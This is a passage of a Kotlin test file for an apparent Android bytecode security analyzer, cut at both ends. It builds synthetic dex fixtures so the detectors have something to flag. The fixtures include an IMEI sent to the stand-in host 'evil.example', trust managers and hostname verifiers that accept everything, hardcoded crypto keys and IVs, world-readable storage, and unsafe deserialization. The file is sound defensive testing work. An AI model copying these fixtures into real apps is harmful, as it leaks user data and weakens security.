                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 0, 0, 0, 0, 0, 0, mathRandom),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_WIDE, 0),
                            ImmutableInstruction23x(Opcode.CMPG_DOUBLE, 4, 0, 5),
                            ImmutableInstruction21t(Opcode.IF_GEZ, 4, 6),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 8, 0, 0, 0, 0, getDeviceId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction23x(Opcode.CMPG_DOUBLE, 4, 0, 5),
                            ImmutableInstruction21t(Opcode.IF_LTZ, 4, 7),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference("TAG")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 4, 2, 0, 0, 0, logI),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 2. ConservativeModel2 (TP): imei -> StringEntity -> httpPost.setEntity -> httpClient.execute(httpPost)
                ImmutableMethod(
                    "Lcom/test/PathSensitiveAct;", "leakViaApache",
                    listOf(
                        ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null),
                        ImmutableMethodParameter("Lorg/apache/http/client/HttpClient;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        7, // v0..v3 locals, v4=this, v5=tm, v6=httpClient
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 5, 0, 0, 0, 0, getDeviceId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Lorg/apache/http/entity/StringEntity;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 0, 0, 0, 0, strEntityInit),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Lorg/apache/http/client/methods/HttpPost;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("https://evil.example/upload")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 2, 3, 0, 0, 0, httpPostInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 1, 0, 0, 0, setEntity),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 6, 2, 0, 0, 0, httpExec),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(pathSensitiveCls)
        val eng = testEngine(classes)
        val deep = DeepBytecodeSecurityAnalyzer(eng)
        val cls = classes["Lcom/test/PathSensitiveAct;"]!!
        deep.process(cls, MethodContext.buildForClass(cls, eng))
        val findings = deep.finalizeAndGetResults()
        assertThat(findings.map { "${it.sourceMethod}:${it.category}" }).containsExactly(
            "leakViaApache:SENSITIVE_DATA_LEAK"
        )
    }

    @Test
    fun `ComponentAccessAnalyzer rejects Binder calling-permission checks in Service onStartCommand while honoring them in ContentProvider`() {
        val enforceCallingOrSelf = ImmutableMethodReference(
            "Landroid/content/Context;", "enforceCallingOrSelfPermission",
            listOf("Ljava/lang/String;", "Ljava/lang/String;"), "V"
        )
        val logD = ImmutableMethodReference("Landroid/util/Log;", "d", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")

        val svcCls = ImmutableClassDef(
            "Lcom/test/ConfusedService;", AccessFlags.PUBLIC.value, "Landroid/app/Service;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/ConfusedService;", "onStartCommand",
                    listOf(
                        ImmutableMethodParameter("Landroid/content/Intent;", null, null),
                        ImmutableMethodParameter("I", null, null),
                        ImmutableMethodParameter("I", null, null)
                    ),
                    "I", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6, // v0,v1 locals, v2=this, v3=intent, v4=flags, v5=startId
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("com.test.DANGEROUS_PERM")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("denied")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 2, 0, 1, 0, 0, enforceCallingOrSelf),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 0, 1, 0, 0, 0, logD),
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 1),
                            ImmutableInstruction11x(Opcode.RETURN, 0)
                        ),
                        null, null
                    )
                )
            )
        )
        val provCls = ImmutableClassDef(
            "Lcom/test/GuardedProvider;", AccessFlags.PUBLIC.value, "Landroid/content/ContentProvider;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/GuardedProvider;", "query",
                    listOf(
                        ImmutableMethodParameter("Landroid/net/Uri;", null, null),
                        ImmutableMethodParameter("[Ljava/lang/String;", null, null),
                        ImmutableMethodParameter("Ljava/lang/String;", null, null),
                        ImmutableMethodParameter("[Ljava/lang/String;", null, null),
                        ImmutableMethodParameter("Ljava/lang/String;", null, null)
                    ),
                    "Landroid/database/Cursor;", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        9, // v0..v2 locals, v3=this, v4..v8 params
                        listOf(
                            ImmutableInstruction35c(
                                Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0,
                                ImmutableMethodReference("Landroid/content/ContentProvider;", "getContext", emptyList(), "Landroid/content/Context;")
                            ),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("com.test.DANGEROUS_PERM")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("denied")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 0, 1, 2, 0, 0, enforceCallingOrSelf),
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 0),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(svcCls, provCls)
        val eng = testEngine(classes)
        val manifest = ManifestAnalysis(
            packageName = "com.test",
            activities = emptyList(),
            services = listOf(ExportedComponent("com.test.ConfusedService", isExported = true, permission = null, intentFilters = emptyList())),
            receivers = emptyList(),
            providers = listOf(
                ProviderComponent(
                    name = "com.test.GuardedProvider",
                    authority = "com.test.auth",
                    isExported = true,
                    permission = null,
                    readPermission = null,
                    writePermission = null,
                    grantUriPermissions = false,
                    pathPermissions = emptyList()
                )
            ),
            customPermissions = listOf("com.test.DANGEROUS_PERM"),
            customPermissionProtectionLevels = mapOf("com.test.DANGEROUS_PERM" to "dangerous"),
            targetSdkVersion = 34
        )

        val access = ComponentAccessAnalyzer(eng)
        val svcProfile = requireNotNull(access.analyzeService(manifest.services.single(), manifest))
        val provProfile = requireNotNull(access.analyzeProvider(manifest.providers.single(), manifest))

        assertThat(svcProfile.unguardedEntries).contains("onStartCommand")
        assertThat(provProfile.unguardedMethods).isEmpty()
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer detects 1-hop resource crypto key, static IV, PBE salt, world storage, and external-storage ObjectInputStream`() {
        val getBytes = ImmutableMethodReference("Ljava/lang/String;", "getBytes", emptyList(), "[B")
        val toCharArray = ImmutableMethodReference("Ljava/lang/String;", "toCharArray", emptyList(), "[C")
        val sksInit = ImmutableMethodReference("Ljavax/crypto/spec/SecretKeySpec;", "<init>", listOf("[B", "Ljava/lang/String;"), "V")
        val ivInit = ImmutableMethodReference("Ljavax/crypto/spec/IvParameterSpec;", "<init>", listOf("[B"), "V")
        val cipherInit = ImmutableMethodReference(
            "Ljavax/crypto/Cipher;", "init",
            listOf("I", "Ljava/security/Key;", "Ljava/security/spec/AlgorithmParameterSpec;"), "V"
        )
        val pbeInit = ImmutableMethodReference("Ljavax/crypto/spec/PBEKeySpec;", "<init>", listOf("[C", "[B", "I", "I"), "V")
        val resGetStr = ImmutableMethodReference("Landroid/content/res/Resources;", "getString", listOf("I"), "Ljava/lang/String;")
        val encHelperRef = ImmutableMethodReference(
            "Lcom/test/CryptoHelper;", "encryptAndDerive",
            listOf("Ljava/lang/String;", "Ljava/lang/String;", "Ljava/lang/String;"), "V"
        )
        val decHelperRef = ImmutableMethodReference(
            "Lcom/test/CryptoHelper;", "decryptOnly",
            listOf("Ljavax/crypto/Cipher;", "Ljava/lang/String;"), "V"
        )
        val getPrefs = ImmutableMethodReference("Landroid/content/Context;", "getSharedPreferences", listOf("Ljava/lang/String;", "I"), "Landroid/content/SharedPreferences;")
        val getExtFilesDir = ImmutableMethodReference("Landroid/content/Context;", "getExternalFilesDir", listOf("Ljava/lang/String;"), "Ljava/io/File;")
        val fileInit = ImmutableMethodReference("Ljava/io/File;", "<init>", listOf("Ljava/io/File;", "Ljava/lang/String;"), "V")
        val fisInit = ImmutableMethodReference("Ljava/io/FileInputStream;", "<init>", listOf("Ljava/io/File;"), "V")
        val oisInit = ImmutableMethodReference("Ljava/io/ObjectInputStream;", "<init>", listOf("Ljava/io/InputStream;"), "V")
        val readObject = ImmutableMethodReference("Ljava/io/ObjectInputStream;", "readObject", emptyList(), "Ljava/lang/Object;")
        val objInit = ImmutableMethodReference("Ljava/lang/Object;", "<init>", emptyList(), "V")
        val lambdaInit = ImmutableMethodReference("Lcom/test/DeserLambda;", "<init>", listOf("Ljava/io/File;"), "V")
        val lambdaField = ImmutableFieldReference("Lcom/test/DeserLambda;", "f\$0", "Ljava/io/File;")

        val helperCls = ImmutableClassDef(
            "Lcom/test/CryptoHelper;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/CryptoHelper;", "encryptAndDerive",
                    listOf(
                        ImmutableMethodParameter("Ljava/lang/String;", null, null),
                        ImmutableMethodParameter("Ljava/lang/String;", null, null),
                        ImmutableMethodParameter("Ljava/lang/String;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        9, // v0..v5 locals, v6=keyStr, v7=ivStr, v8=saltStr
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 6, 0, 0, 0, 0, getBytes),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljavax/crypto/spec/SecretKeySpec;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("AES")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 1, 0, 2, 0, 0, sksInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 7, 0, 0, 0, 0, getBytes),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Ljavax/crypto/spec/IvParameterSpec;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 3, 0, 0, 0, 0, ivInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 6, 0, 0, 0, 0, toCharArray),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 4),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 8, 0, 0, 0, 0, getBytes),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 5, ImmutableTypeReference("Ljavax/crypto/spec/PBEKeySpec;")),
                            ImmutableInstruction21s(Opcode.CONST_16, 2, 1000),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 5, 5, 4, 0, 2, 2, pbeInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // Decryption-only Cipher.init(2, key, IvParameterSpec(const)) must NOT fire STATIC_CRYPTO_IV
                ImmutableMethod(
                    "Lcom/test/CryptoHelper;", "decryptOnly",
                    listOf(
                        ImmutableMethodParameter("Ljavax/crypto/Cipher;", null, null),
                        ImmutableMethodParameter("Ljava/lang/String;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        6, // v0..v3 locals, v4=cipher, v5=ivStr
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 5, 0, 0, 0, 0, getBytes),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljavax/crypto/spec/IvParameterSpec;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 0, 0, 0, 0, ivInit),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 2), // DECRYPT_MODE
                            ImmutableInstruction11n(Opcode.CONST_4, 3, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 4, 4, 2, 3, 1, 0, cipherInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val callerCls = ImmutableClassDef(
            "Lcom/test/CryptoCaller;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/CryptoCaller;", "run",
                    listOf(ImmutableMethodParameter("Landroid/content/res/Resources;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        8, // v0..v5 locals, v6=this, v7=res
                        listOf(
                            ImmutableInstruction31i(Opcode.CONST, 0, 0x7f0b0001),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 7, 0, 0, 0, 0, resGetStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction31i(Opcode.CONST, 0, 0x7f0b0002),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 7, 0, 0, 0, 0, resGetStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction31i(Opcode.CONST, 0, 0x7f0b0003),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 7, 0, 0, 0, 0, resGetStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 3, 1, 2, 3, 0, 0, encHelperRef),
                            ImmutableInstruction11n(Opcode.CONST_4, 4, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 4, 2, 0, 0, 0, decHelperRef),
                            // World-readable SharedPreferences (mode = 1) + safe MODE_PRIVATE (mode = 0)
                            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference("prefs")),
                            ImmutableInstruction11n(Opcode.CONST_4, 5, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 6, 4, 5, 0, 0, getPrefs),
                            ImmutableInstruction11n(Opcode.CONST_4, 5, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 6, 4, 5, 0, 0, getPrefs),
                            // Capture external-storage File in DeserLambda
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 6, 5, 0, 0, 0, getExtFilesDir),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/io/File;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("user.dat")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 1, 0, 2, 0, 0, fileInit),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Lcom/test/DeserLambda;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 3, 1, 0, 0, 0, lambdaInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val lambdaCls = ImmutableClassDef(
            "Lcom/test/DeserLambda;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null,
            listOf(ImmutableField("Lcom/test/DeserLambda;", "f\$0", "Ljava/io/File;", AccessFlags.PUBLIC.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/DeserLambda;", "<init>",
                    listOf(ImmutableMethodParameter("Ljava/io/File;", null, null)),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(
                        2,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, objInit),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 1, 0, lambdaField),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/DeserLambda;", "onClick", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4, // v0..v2 locals, v3=this
                        listOf(
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 3, lambdaField),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/io/FileInputStream;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 0, 0, 0, 0, fisInit),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Ljava/io/ObjectInputStream;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 2, 1, 0, 0, 0, oisInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, readObject),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(helperCls, callerCls, lambdaCls)
        val eng = testEngine(
            classes,
            resourceStringsById = mapOf(
                0x7f0b0001 to "hardcoded_aes_key_1234",
                0x7f0b0002 to "0123456789abcdef",
                0x7f0b0003 to "constant_pbe_salt"
            )
        )
        val deep = DeepBytecodeSecurityAnalyzer(eng)
        for (c in classes.values) {
            deep.process(c, MethodContext.buildForClass(c, eng))
        }
        val findings = deep.finalizeAndGetResults()
        assertThat(findings.map { "${it.sourceMethod}:${it.category}" }.distinct()).containsExactly(
            "encryptAndDerive:HARDCODED_CRYPTO_KEY",
            "encryptAndDerive:STATIC_CRYPTO_IV",
            "encryptAndDerive:PBE_CONSTANT_SALT",
            "encryptAndDerive:PBE_LOW_ITERATIONS",
            "run:WORLD_ACCESSIBLE_STORAGE",
            "onClick:UNSAFE_DESERIALIZATION"
        )
    }

    @Test
    fun `TLS verifiers, unused library singletons, WebView Intent parseUri, and external-storage WebView load are accurately distinguished`() {
        val objInit = ImmutableMethodReference("Ljava/lang/Object;", "<init>", emptyList(), "V")
        val checkSrvRef = ImmutableMethodReference(
            "Ljavax/net/ssl/X509TrustManager;", "checkServerTrusted",
            listOf("[Ljava/security/cert/X509Certificate;", "Ljava/lang/String;"), "V"
        )
        val parseUri = ImmutableMethodReference("Landroid/content/Intent;", "parseUri", listOf("Ljava/lang/String;", "I"), "Landroid/content/Intent;")
        val startActivity = ImmutableMethodReference("Landroid/content/Context;", "startActivity", listOf("Landroid/content/Intent;"), "V")
        val getPackage = ImmutableMethodReference("Landroid/content/Intent;", "getPackage", emptyList(), "Ljava/lang/String;")
        val loadUrl = ImmutableMethodReference("Landroid/webkit/WebView;", "loadUrl", listOf("Ljava/lang/String;"), "V")
        val noopField = ImmutableFieldReference("Lcom/test/UnusedNoopVerifier;", "INSTANCE", "Lcom/test/UnusedNoopVerifier;")
        val noopInit = ImmutableMethodReference("Lcom/test/UnusedNoopVerifier;", "<init>", emptyList(), "V")
        val badTmInit = ImmutableMethodReference("Lcom/test/BadTrustManager;", "<init>", emptyList(), "V")
        val safeTmInit = ImmutableMethodReference("Lcom/test/SafeTrustManager;", "<init>", emptyList(), "V")
        val badHvInit = ImmutableMethodReference("Lcom/test/BadHostnameVerifier;", "<init>", emptyList(), "V")

        // 1. BadTrustManager (instantiated, empty checkServerTrusted) -> INSECURE_TRUST_MANAGER
        val badTm = ImmutableClassDef(
            "Lcom/test/BadTrustManager;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;",
            listOf("Ljavax/net/ssl/X509TrustManager;"), null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/BadTrustManager;", "<init>", emptyList(), "V",
                    AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(1, listOf(ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, objInit), ImmutableInstruction10x(Opcode.RETURN_VOID)), null, null)
                ),
                ImmutableMethod(
                    "Lcom/test/BadTrustManager;", "checkServerTrusted",
                    listOf(ImmutableMethodParameter("[Ljava/security/cert/X509Certificate;", null, null), ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(3, listOf(ImmutableInstruction10x(Opcode.RETURN_VOID)), null, null)
                )
            )
        )
        // 2. SafeTrustManager (delegates to standard TrustManager.checkServerTrusted) -> CLEAN
        val safeTmField = ImmutableFieldReference("Lcom/test/SafeTrustManager;", "delegate", "Ljavax/net/ssl/X509TrustManager;")
        val safeTm = ImmutableClassDef(
            "Lcom/test/SafeTrustManager;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;",
            listOf("Ljavax/net/ssl/X509TrustManager;"), null, null,
            listOf(ImmutableField("Lcom/test/SafeTrustManager;", "delegate", "Ljavax/net/ssl/X509TrustManager;", AccessFlags.PRIVATE.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/SafeTrustManager;", "<init>", emptyList(), "V",
                    AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(1, listOf(ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, objInit), ImmutableInstruction10x(Opcode.RETURN_VOID)), null, null)
                ),
                ImmutableMethod(
                    "Lcom/test/SafeTrustManager;", "checkServerTrusted",
                    listOf(ImmutableMethodParameter("[Ljava/security/cert/X509Certificate;", null, null), ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4, // v0 local, v1=this, v2=chain, v3=authType
                        listOf(
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 1, safeTmField),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 3, 0, 2, 3, 0, 0, checkSrvRef),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )
        // 3. UnusedNoopVerifier (self-instantiated only in own <clinit>, never used by app) -> CLEAN
        val unusedNoop = ImmutableClassDef(
            "Lcom/test/UnusedNoopVerifier;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;",
            listOf("Ljavax/net/ssl/HostnameVerifier;"), null, null,
            listOf(ImmutableField("Lcom/test/UnusedNoopVerifier;", "INSTANCE", "Lcom/test/UnusedNoopVerifier;", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/UnusedNoopVerifier;", "<clinit>", emptyList(), "V",
                    AccessFlags.STATIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(
                        1,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lcom/test/UnusedNoopVerifier;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, noopInit),
                            ImmutableInstruction21c(Opcode.SPUT_OBJECT, 0, noopField),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/UnusedNoopVerifier;", "verify",
                    listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null), ImmutableMethodParameter("Ljavax/net/ssl/SSLSession;", null, null)),
                    "Z", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(ImmutableInstruction11n(Opcode.CONST_4, 0, 1), ImmutableInstruction11x(Opcode.RETURN, 0)),
                        null, null
                    )
                )
            )
        )
        // 4. BadHostnameVerifier (instantiated by app, always returns true) -> INSECURE_HOSTNAME_VERIFIER
        val badHv = ImmutableClassDef(
            "Lcom/test/BadHostnameVerifier;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;",
            listOf("Ljavax/net/ssl/HostnameVerifier;"), null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/BadHostnameVerifier;", "<init>", emptyList(), "V",
                    AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(1, listOf(ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, objInit), ImmutableInstruction10x(Opcode.RETURN_VOID)), null, null)
                ),
                ImmutableMethod(
                    "Lcom/test/BadHostnameVerifier;", "verify",
                    listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null), ImmutableMethodParameter("Ljavax/net/ssl/SSLSession;", null, null)),
                    "Z", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(ImmutableInstruction11n(Opcode.CONST_4, 0, 1), ImmutableInstruction11x(Opcode.RETURN, 0)),
                        null, null
                    )
                )
            )
        )
        // 5. Host instantiating BadTrustManager, SafeTrustManager, BadHostnameVerifier (but NOT UnusedNoopVerifier)
        val tlsHost = ImmutableClassDef(
            "Lcom/test/TlsHost;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/TlsHost;", "setup", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        2,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lcom/test/BadTrustManager;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, badTmInit),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lcom/test/SafeTrustManager;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, safeTmInit),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lcom/test/BadHostnameVerifier;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, badHvInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(badTm, safeTm, unusedNoop, badHv, tlsHost)
        val eng = testEngine(classes)
        val deep = DeepBytecodeSecurityAnalyzer(eng)
        for (c in classes.values) {
            deep.process(c, MethodContext.buildForClass(c, eng))
        }
        assertThat(deep.finalizeAndGetResults().map { "${it.sourceClass}:${it.category}" }).containsExactly(
            "Lcom/test/BadTrustManager;:INSECURE_TRUST_MANAGER",
            "Lcom/test/BadHostnameVerifier;:INSECURE_HOSTNAME_VERIFIER"
        )

        // 6. WebViewClient.shouldOverrideUrlLoading Intent.parseUri: unsanitized -> flag; getPackage() validated -> clean
        val unsafeParseUri = listOf(
            ImmutableInstruction11n(Opcode.CONST_4, 0, 1),
            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 3, 0, 0, 0, 0, parseUri),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 1, 0, 0, 0, startActivity),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val safeParseUri = listOf(
            ImmutableInstruction11n(Opcode.CONST_4, 0, 1),
            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 3, 0, 0, 0, 0, parseUri),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, getPackage),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 1, 0, 0, 0, startActivity),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        // 7. WebView external storage file:// load -> flag; bundled android_asset -> clean
        val extWebLoad = listOf(
            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("file:///sdcard/index.html")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 0, 0, 0, 0, loadUrl),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val assetWebLoad = listOf(
            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("file:///android_asset/index.html")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 0, 0, 0, 0, loadUrl),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val detector = SecurityPatternDetector(testEngine())
